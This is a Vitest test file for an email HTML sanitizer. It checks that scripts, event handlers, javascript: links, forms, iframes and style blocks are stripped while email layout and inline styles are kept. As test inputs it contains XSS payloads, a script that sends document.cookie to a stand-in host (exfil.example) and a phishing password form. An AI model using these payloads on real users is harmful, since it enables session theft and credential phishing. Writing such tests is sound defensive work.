import { describe, expect, it } from "vitest"

import { MAX_SANITIZED_HTML_CHARS } from "../src/sanitize.js"
import { transactionalEmailHtml } from "./fixtures/transactional-email.js"
import { openLinks, sanitize } from "./test-support.js"

describe("render", async () => {
  it("strips script tags and inline event handlers", async () => {
    const { html } = await sanitize(
      '<p onmouseover="alert(2)">hi</p><script>alert(1)</script>' +
        '<img src="data:image/gif;base64,R0lGOD" onerror="alert(3)">'
    )

    expect(html).not.toContain("<script")
    expect(html).not.toContain("alert(1)")
    expect(html).not.toContain("onmouseover")
    expect(html).not.toContain("onerror")
    expect(html).toContain("hi")
  })

  it("strips javascript: URIs from links", async () => {
    const { html } = await sanitize('<a href="javascript:alert(1)">click</a>')

    expect(html).not.toContain("javascript:")
    expect(html).toContain("click")
  })

  it("strips object, embed, base, and form-related tags", async () => {
    const { html } = await sanitize(
      '<base href="https://evil.example/">' +
        '<object data="https://evil.example/x.swf"></object>' +
        '<embed src="https://evil.example/x.swf">' +
        '<form action="https://evil.example/steal"><input name="password"></form>' +
        '<iframe src="https://evil.example"></iframe>' +
        "<p>survivor</p>"
    )

    for (const tag of [
      "<base",
      "<object",
      "<embed",
      "<form",
      "<input",
      "<iframe",
    ]) {
      expect(html).not.toContain(tag)
    }
    expect(html).toContain("survivor")
  })

  it("drops style tags entirely but keeps inline style attributes", async () => {
    const { html } = await sanitize(
      '<style>a::after { content: "https://mybank.com" }</style>' +
        '<p style="color: red">styled</p>'
    )

    expect(html).not.toContain("<style")
    expect(html).not.toContain("mybank.com")
    expect(html).toContain('style="color: red"')
  })

  it("renders a realistic transactional email with styling intact", async () => {
    const { html } = await sanitize(transactionalEmailHtml)

    expect(html).toContain("New sign in to your account")
    expect(html).toContain("Sign out of this device")
    // The styled <body> background survives on the unwrapping wrapper.
    expect(html).toContain(
      'style="background-color: #f4f4f7; background-color: #f4f4f7; margin: 0px; padding: 0px"'
    )
    // Cards and buttons keep their inline design.
    expect(html).toContain("border-radius: 6px")
    expect(html).toContain("background-color: #ffffff")
    // The hidden preheader stays hidden.
    expect(html).toMatch(/style="display: none;[^"]*visibility: hidden"/)
    // Links go through the link confirmation.
    const destinations = (await openLinks(html)).map((decision) =>
      decision.kind === "confirm" ? decision.destination.href : decision
    )

    expect(destinations).toContain(
      "https://accounts.example.com/sessions/revoke?ticket=redacted"
    )
    expect(html).not.toContain("<style")
    expect(html).not.toContain("mso")
    expect(html).not.toContain('href="https://accounts.example.com')
  })

  it("keeps common email layout markup", async () => {
    const { html } = await sanitize(
      '<table width="600" cellpadding="0"><tr><td align="center" bgcolor="#ffffff">' +
        '<p style="font-size: 14px">Newsletter</p></td></tr></table>'
    )

    expect(html).toContain("<table")
    expect(html).toContain('align="center"')
    expect(html).toContain('style="font-size: 14px"')
    expect(html).toContain("Newsletter")
  })

  it("bounds pathological input size", async () => {
    const { html } = await sanitize(
      `<p>start</p>${"a".repeat(MAX_SANITIZED_HTML_CHARS)}<script>alert(1)</script>`
    )

    expect(html).not.toContain("<script")
    expect(html.length).toBeLessThanOrEqual(MAX_SANITIZED_HTML_CHARS + 1024)
  })

  it("neutralizes a full malicious inbound fixture", async () => {
    const fixture = `
      <div>
        <script>fetch("https://exfil.example/steal?c="+document.cookie)</script>
        <iframe src="https://exfil.example/frame"></iframe>
        <form action="https://exfil.example/phish" method="post">
          <label>Password <input type="password" name="p"></label>
          <button>Log in</button>
        </form>
        <img src="https://exfil.example/pixel.gif?id=42">
        <a href="javascript:void(fetch('https://exfil.example'))">win a prize</a>
        <a href="https://exfil.example/login">https://intranet.acme.example</a>
        <style>@import "https://exfil.example/css";</style>
        <base href="https://exfil.example/">
        <p>legitimate content</p>
      </div>
    `
    const { html, hasRemoteImages } = await sanitize(fixture)

    expect(html).not.toContain("<script")
    expect(html).not.toContain("<iframe")
    expect(html).not.toContain("<form")
    expect(html).not.toContain("<input")
    expect(html).not.toContain("<base")
    expect(html).not.toContain("javascript:")
    expect(html).not.toContain("@import")
    // The only exfil.example occurrence left is inert: the disabled image
    // URL in data-original-src. Links carry their destination in a token.
    expect(html).not.toMatch(/(?<!data-original-)src="https:\/\/exfil\.example/)
    expect(html).not.toMatch(/href="https:\/\/exfil\.example/)
    expect(html).toContain("legitimate content")
    expect(hasRemoteImages).toBe(true)
  })
})
